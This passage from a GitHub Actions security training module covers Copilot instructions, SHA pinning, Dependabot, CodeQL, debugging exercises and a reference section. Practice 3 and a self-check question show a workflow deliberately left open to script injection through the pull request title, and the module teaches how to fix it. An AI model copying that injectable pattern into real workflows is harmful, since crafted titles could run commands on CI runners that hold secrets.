Practical safeguards that cost little:

- Run **actionlint**, a free linter for workflow files, before you commit. It catches wrong keys, bad expressions and many injection patterns.
- Treat the `.github/` folder as sensitive. Add a `CODEOWNERS` entry so a named group must review every change there, and require pull request review through a ruleset.
- Test new workflows on a branch of a sandbox repository before they reach one with secrets.
- Never paste secrets, tokens or customer data into a prompt or into a log you share.

### 5.4 Teach Copilot your standards

Module 02 showed custom instructions. A path-specific instruction file applies only when Copilot works on matching files. Save the example below as `.github/instructions/workflows.instructions.md`:

```markdown
---
applyTo: ".github/workflows/**"
---

# Rules for GitHub Actions workflows

- Start every workflow with a top-level `permissions: contents: read` and widen it per job only when needed.
- Add `timeout-minutes` to every job.
- Pin every third-party action to a full commit SHA with the version in a comment.
- Never place `${{ }}` expressions that contain event data inside `run:` scripts. Pass them through `env:` instead.
- Do not use `pull_request_target`.
- Use `ubuntu-latest` unless the request names another runner.
```

The instructions make drafts closer to your standard. They do not replace review.

### 5.5 Prompts to try

- "Write a GitHub Actions workflow for a .NET 8 solution that restores, builds and tests on pull requests to main. Use least-privilege permissions, a job timeout and NuGet caching."
- "Explain this workflow step by step. List every permission and secret it uses, and say what could go wrong."
- "Review this workflow for security problems: script injection, broad permissions, unpinned actions and risky triggers. Give the smallest fix for each."
- "This job failed. Here is the log of the failed step. What is the most likely cause, and what is the smallest change that fixes it?"

---

## 6. Well-Architected view and practice exercises

### 6.1 Well-Architected view

The outline for this module does not list a framework topic, but this module is where two pillars of the GitHub Well-Architected Framework show up most clearly. Remember from earlier modules that the framework's pillars are Productivity, Collaboration, Application Security, Governance and Architecture.

| Pillar | Where it appears in this module |
| --- | --- |
| Application Security | Pinned actions, least-privilege tokens, safe handling of untrusted input, CodeQL, dependency review, Dependabot, ephemeral runners |
| Governance | Organisation Actions policies, approval of outside contributors, runner groups, execution protections, audit log, usage and performance metrics |
| Productivity | Copilot for drafting and explaining workflows, right-sized runners, re-runs and debug logging that shorten diagnosis |
| Architecture | Choosing the right runner type, one shared reviewed pipeline instead of copies (Module 07) |

### 6.2 Optional practice exercises

The module has no required lab. Use these exercises in a repository that you own, ideally an organisation-owned sandbox so that you can also try the organisation settings. Each has a skeleton with `____` blanks, a solution hidden under a collapsible heading, and a question to check yourself. Fill in the blanks before you open the solution.

#### Practice 1: Keep your actions pinned and current

**Goal:** pin one action to a full SHA and configure Dependabot to keep it current.

Steps:

1. Choose a workflow file in your repository that uses `actions/checkout`.
2. Find the commit SHA behind its version tag (section 2.3) and change the `uses:` line to the SHA, with the version in a comment.
3. Create `.github/dependabot.yml` from the skeleton.
4. Commit both. In the repository, open **Insights → Dependency graph → Dependabot** and select **Check for updates**.

Skeleton:

```yaml
version: 2

updates:
  - package-ecosystem: "____"
    directory: "____"
    schedule:
      interval: "____"
    cooldown:
      default-days: ____
    groups:
      actions:
        patterns:
          - "____"
```

<details>
<summary>Solution</summary>

```yaml
version: 2

updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    cooldown:
      default-days: 7
    groups:
      actions:
        patterns:
          - "*"
```

</details>

**Check yourself:**

1. Why does the version stay in a comment after the SHA?
2. Which of these changes would Dependabot not make for you: updating the SHA, updating the comment, or reviewing the release notes?

<details>
<summary>Answers</summary>

1. People need to see what the SHA means, and Dependabot reads the comment to know which version the SHA stands for and updates it with the SHA.
2. Reviewing the release notes. Dependabot includes them in the pull request, but a person has to read them and decide whether to merge.

</details>

**Stretch:** In the organisation settings, enable **Require actions to be pinned to a full-length commit SHA** on a test organisation and see which workflow fails first.

#### Practice 2: Add CodeQL scanning

**Goal:** scan the C# code on every push to your default branch and every pull request.

Steps:

1. Create `.github/workflows/codeql.yml` from the skeleton.
2. Commit it to a branch and open a pull request.
3. When the run finishes, open the **Security** tab and then **Code scanning**.

Skeleton:

```yaml
name: CodeQL

on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]
  schedule:
    - cron: '30 3 * * 1'

permissions:
  contents: read

jobs:
  analyze:
    runs-on: ubuntu-latest
    timeout-minutes: 30
    permissions:
      contents: read
      ____: write
      actions: read
    steps:
      - uses: actions/checkout@v7
      - uses: github/codeql-action/____@v4
        with:
          languages: ____
          build-mode: ____
      - uses: github/codeql-action/____@v4
```

<details>
<summary>Solution</summary>

The full workflow is in section 2.6. The blanks are `security-events`, `init`, `csharp`, `none` and `analyze`.

</details>

**Check yourself:**

1. Why is `security-events: write` set on the job and not at the top of the file?
2. What does the `cron` schedule add that the push trigger does not?

<details>
<summary>Answers</summary>

1. Only this job needs to publish results, so only this job gets the extra permission. Keeping the top-level block at `contents: read` means any other job added later starts with minimum rights.
2. A scan when nobody pushes. New CodeQL queries are published regularly, so unchanged code can produce new findings.

</details>

**Stretch:** If you have a branch ruleset, add the code scanning rule so that high-severity results block a merge.

#### Practice 3: Fix a script injection

**Goal:** rewrite an unsafe workflow so that it is not injectable.

Here is a workflow that checks that a pull request title starts with a known prefix. It is unsafe.

```yaml
name: Check pull request title

on:
  pull_request:
    types: [opened, edited]

permissions:
  contents: read

jobs:
  check-title:
    runs-on: ubuntu-latest
    steps:
      - name: Check the title format
        run: |
          if [[ "${{ github.event.pull_request.title }}" =~ ^(feat|fix|docs): ]]; then
            echo "Title format is fine"
          else
            echo "Title must start with feat, fix or docs"
            exit 1
          fi
```

Rewrite the step so that the title is passed as an environment variable.

Skeleton for the step:

```yaml
      - name: Check the title format
        ____:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          if [[ "____" =~ ^(feat|fix|docs): ]]; then
            echo "Title format is fine"
          else
            echo "Title must start with feat, fix or docs"
            exit 1
          fi
```

<details>
<summary>Solution</summary>

```yaml
name: Check pull request title

on:
  pull_request:
    types: [opened, edited]

permissions:
  contents: read

jobs:
  check-title:
    runs-on: ubuntu-latest
    steps:
      - name: Check the title format
        env:
          TITLE: ${{ github.event.pull_request.title }}
        run: |
          if [[ "$TITLE" =~ ^(feat|fix|docs): ]]; then
            echo "Title format is fine"
          else
            echo "Title must start with feat, fix or docs"
            exit 1
          fi
```

</details>

**Check yourself:**

1. Why is the title dangerous inside the script but harmless inside `env`?
2. Which other fields in this event would be unsafe to paste into a script?

<details>
<summary>Answers</summary>

1. The `${{ }}` expression is replaced with the text before the shell starts, so the text becomes part of the script. In `env` the text is only the *value* of a variable, and the shell reads it as data.
2. The pull request body, the branch name (`github.head_ref`), commit messages and review or comment text.

</details>

#### Practice 4: Investigate a failing run

**Goal:** use the monitoring tools on a run that fails on purpose.

Create `.github/workflows/failure-lab.yml`:

```yaml
name: Failure lab

on:
  workflow_dispatch:
    inputs:
      fail:
        description: Make the second step fail
        type: boolean
        default: true

permissions:
  contents: read

jobs:
  lab:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - name: Show debug state
        run: echo "Debug logging flag is '${{ runner.debug }}'"

      - name: Step that may fail
        if: ${{ inputs.fail }}
        run: |
          echo "Simulated failure: configuration file not found"
          exit 1

      - name: Final step
        run: echo "Reached the end"
```

Tasks:

1. Run it from the **Actions** tab with `fail` ticked. Find the annotation that names the failed step.
2. On the failed job page, select **Explain error** and read what Copilot suggests. Decide whether you agree.
3. Re-run the failed job with **Enable debug logging** ticked. Compare the log with the first attempt. Download the log archive and find the `runner-diagnostic-logs` folder.
4. Run the workflow again with `fail` unticked.
5. Open **Insights → Actions Performance Metrics** and look for this workflow's failure rate. The data can take a little while to appear.
6. In an organisation, open the audit log and find the last Actions setting that was changed.

**Check yourself:**

1. Why does a re-run not help if you changed the workflow file after the first attempt?
2. What is the value of the debug flag in the first step on a normal run, and on a run with debug logging?

<details>
<summary>Answers</summary>

1. A re-run uses the same commit and workflow file as the original attempt. A fix needs a new commit and therefore a new run.
2. On a normal run the flag is empty. With debug logging it is `1`.

</details>

---

## 7. Reference

### 7.1 Glossary

| Term | Meaning |
| --- | --- |
| Runner | A machine that runs one job at a time |
| GitHub-hosted runner | A virtual machine run by GitHub, fresh for every job |
| Larger runner | A GitHub-hosted runner with more resources and features such as static IP and private networking |
| Self-hosted runner | A machine you provide and maintain, registered with GitHub |
| Ephemeral runner | A runner that takes one job and is then removed |
| Runner group | A set of runners with access rules for repositories and workflows |
| Runner scale set, ARC | Autoscaling pool of self-hosted runners, with Actions Runner Controller as the Kubernetes implementation |
| Commit SHA pinning | Using the 40-character commit identifier of an action instead of a movable tag |
| Dependabot version updates | Pull requests that keep dependencies, including actions, current |
| Cooldown | A waiting period after a release before Dependabot proposes it |
| CodeQL | GitHub's code analysis engine for finding vulnerabilities |
| Build mode | How CodeQL builds a compiled language: `none`, `autobuild` or `manual` |
| Dependency review | A check that blocks pull requests which add vulnerable packages |
| Script injection | Untrusted text becoming part of a shell command through an expression |
| Pwn request | A privileged workflow that runs code from an untrusted pull request |
| Execution protection | An Actions policy that limits who or what may start workflows |
| Policy insights | A view of the runs that a policy blocked or would block |
| Usage metrics | Dashboard of minutes by workflow, repository and runner type |
| Performance metrics | Dashboard of run time, queue time and failure rate |
| Audit log | Record of administrative actions in an organisation |
| Step debug logging | Extra log detail from steps, turned on with `ACTIONS_STEP_DEBUG` |
| Runner diagnostic logging | Extra logs about the runner itself, turned on with `ACTIONS_RUNNER_DEBUG` |

### 7.2 Cheat sheet

| Need | Use |
| --- | --- |
| Pin an action | `uses: owner/action@<40-character-sha> # v1.2.3` |
| Find the SHA of a tag | `git ls-remote https://github.com/OWNER/REPO 'refs/tags/TAG*'` |
| Keep actions current | `.github/dependabot.yml` with `package-ecosystem: "github-actions"` |
| Wait before adopting releases | `cooldown: default-days: 7` |
| Remove all token permissions | `permissions: {}` |
| Read-only default | `permissions: contents: read` at the top |
| Publish code scanning results | `permissions: security-events: write` on the job |
| Avoid script injection | `env: NAME: ${{ ... }}` and `"$NAME"` in the script |
| Allow-list actions | Organisation settings → Actions → General → allow select actions, with patterns |
| Block an action | A pattern with a leading `!`, for example `!owner/action@*` |
| Require pinned actions | Checkbox under the allowed actions policy |
| Approval for outside contributors | Actions → General → Approval for running fork pull request workflows |
| Debug a single re-run | Re-run dialog → Enable debug logging |
| Debug every run | Secret or variable `ACTIONS_STEP_DEBUG=true`, `ACTIONS_RUNNER_DEBUG=true` |
| See cost drivers | Insights → Actions Usage Metrics |
| See failures and queue times | Insights → Actions Performance Metrics |
| Who changed a setting | Organisation settings → Archive → Logs → Audit log |
| Explain a failed job | Failed job page or pull request merge box → Explain error |

### 7.3 Self-check questions

Try to answer each question, then open the answer.

1. Why can a public repository safely use standard GitHub-hosted runners but not an ordinary self-hosted runner?
2. Give two reasons to choose a larger runner.
3. What makes a self-hosted runner safer, and what does a runner group add?
4. What happens to a job when no online runner matches its labels?
5. Why is a version tag a weaker reference than a commit SHA, and what does Dependabot add to pinning?
6. What does `permissions: {}` do, and why set permissions at the top of a workflow?
7. Why is `run: echo "${{ github.event.issue.title }}"` dangerous, and how do you fix it?
8. What is the weakness of the two "first-time contributor" approval levels?
9. In the allowed actions policy, what is the effect of an entry that starts with `!`?
10. Name two ways to turn on debug logging.
11. Which dashboard shows how long jobs wait for a runner, and who can open it?
12. Why does a re-run not pick up a workflow fix you pushed later?
13. How far back does the organisation audit log go in the web interface, and what would a regulated company do about it?
14. List four items you would check before merging a workflow that Copilot wrote.

<details>
<summary>Answers</summary>

1. A standard hosted runner is a fresh virtual machine for each job, so a malicious pull request cannot leave anything behind or reach your network. An ordinary self-hosted runner is a persistent machine in your environment, and anyone who can open a pull request could try to run code on it.
2. The build is too slow on a standard runner, or you need a static IP address, private network access, a GPU or runner groups.
3. Making it ephemeral (one job, then removed) and isolating it from sensitive networks. A runner group controls which repositories and workflows may use the runner.
4. It waits in the queue until a matching runner comes online, which looks like a job stuck at "Queued".
5. A tag can be moved by its owner, so the code behind it can change without any change in your repository. A SHA identifies one exact commit. Dependabot opens reviewed pull requests to move the SHA to newer releases so that you do not fall behind.
6. It removes all permissions from the token. Setting permissions at the top makes the safe level the default, and you widen it per job only where needed.
7. The expression is replaced with the title before the shell runs, so a title that contains shell syntax runs as a command. Pass the title through `env:` and refer to `"$TITLE"` in the script.
8. They stop requiring approval once the person has had any commit or pull request merged, so a trivial change makes someone trusted. Use the "all outside collaborators" level for sensitive repositories.
9. It blocks that action or version, and the block list is evaluated last, overriding anything that would otherwise allow it.
10. Tick **Enable debug logging** when re-running, or set the secret or variable `ACTIONS_STEP_DEBUG` (and `ACTIONS_RUNNER_DEBUG` for runner logs) to `true`.
11. Actions Performance Metrics, under Insights. Organisation owners and people with the "View organization Actions metrics" permission can see organisation metrics, and people with the base repository role can see repository metrics.
12. A re-run uses the same commit and workflow file as the original run. A fix needs a new commit.
13. The last 180 days. A regulated company would stream or export the log to its own monitoring system to keep a longer history.
14. Any four of: triggers, permissions, action versions and pinning, inputs that exist, expressions inside scripts, secrets handling, runner choice, timeouts and cost controls, and a test run on a branch.

</details>

### 7.4 Key takeaways

- Choose the simplest runner that does the job. Hosted runners are safest and need no maintenance. Larger runners add static IPs, private networking and size. Self-hosted runners give control and bring responsibility, and must be ephemeral and isolated.
- Cost follows minutes and storage. Waste is the usual problem, so use timeouts, concurrency, filters, caching, right-sized runners and a budget.
- Treat every third-party action as code you run with your secrets. Pin to a full SHA, allow-list sources, and let Dependabot propose updates that you review.
- Give the token the least privilege, keep untrusted text out of scripts, and avoid `pull_request_target`.
- Use CodeQL, dependency review and Dependabot together: code, packages and pipeline each get a check.
- Organisation policies make the safe path the default: allowed actions, SHA pinning, approval for outside collaborators, read-only tokens, runner groups and execution protections.
- Monitor with run history, re-runs, debug logging, usage and performance metrics, and the audit log. A re-run repeats the same commit.
- Copilot can draft, explain and diagnose workflows. A person must review the permissions, actions, expressions and triggers before anything is merged.

### 7.5 Where to read more

- [About GitHub Actions runners](https://docs.github.com/en/actions/concepts/runners)
- [Requirements for self-hosted runner machines](https://docs.github.com/en/actions/reference/runners/self-hosted-runners)
- [About larger runners](https://docs.github.com/en/enterprise-cloud@latest/actions/concepts/runners/larger-runners)
- [GitHub Actions pricing update (December 2025 changelog)](https://github.blog/changelog/2025-12-16-coming-soon-simpler-pricing-and-a-better-experience-for-github-actions/)
- [Secure use reference for GitHub Actions](https://docs.github.com/en/actions/reference/security/secure-use)
- [Securely using pull_request_target](https://docs.github.com/en/actions/reference/security/securely-using-pull_request_target)
- [Keeping your actions up to date with Dependabot](https://docs.github.com/en/code-security/dependabot/working-with-dependabot/keeping-your-actions-up-to-date-with-dependabot)
- [Optimizing the creation of pull requests for Dependabot version updates](https://docs.github.com/en/code-security/tutorials/secure-your-dependencies/optimizing-pr-creation-version-updates)
- [CodeQL for compiled languages](https://docs.github.com/en/code-security/concepts/code-scanning/codeql/codeql-for-compiled-languages)
- [Disabling or limiting GitHub Actions for your organization](https://docs.github.com/en/organizations/managing-organization-settings/disabling-or-limiting-github-actions-for-your-organization)
- [Actions policy: blocking and SHA pinning (changelog)](https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/)
- [Control workflow execution with policies](https://docs.github.com/en/enterprise-cloud@latest/actions/how-tos/administer/control-workflow-execution)
- [Approving workflow runs from forks](https://docs.github.com/en/actions/how-tos/manage-workflow-runs/approve-runs-from-forks)
- [Enabling debug logging](https://docs.github.com/en/actions/how-tos/monitor-workflows/enable-debug-logging)
- [Viewing GitHub Actions metrics](https://docs.github.com/en/actions/how-tos/administer/view-metrics)
- [Troubleshooting workflows, including Explain error](https://docs.github.com/en/actions/how-tos/troubleshoot-workflows)
- [Reviewing the audit log for your organization](https://docs.github.com/en/organizations/keeping-your-organization-secure/managing-security-settings-for-your-organization/reviewing-the-audit-log-for-your-organization)
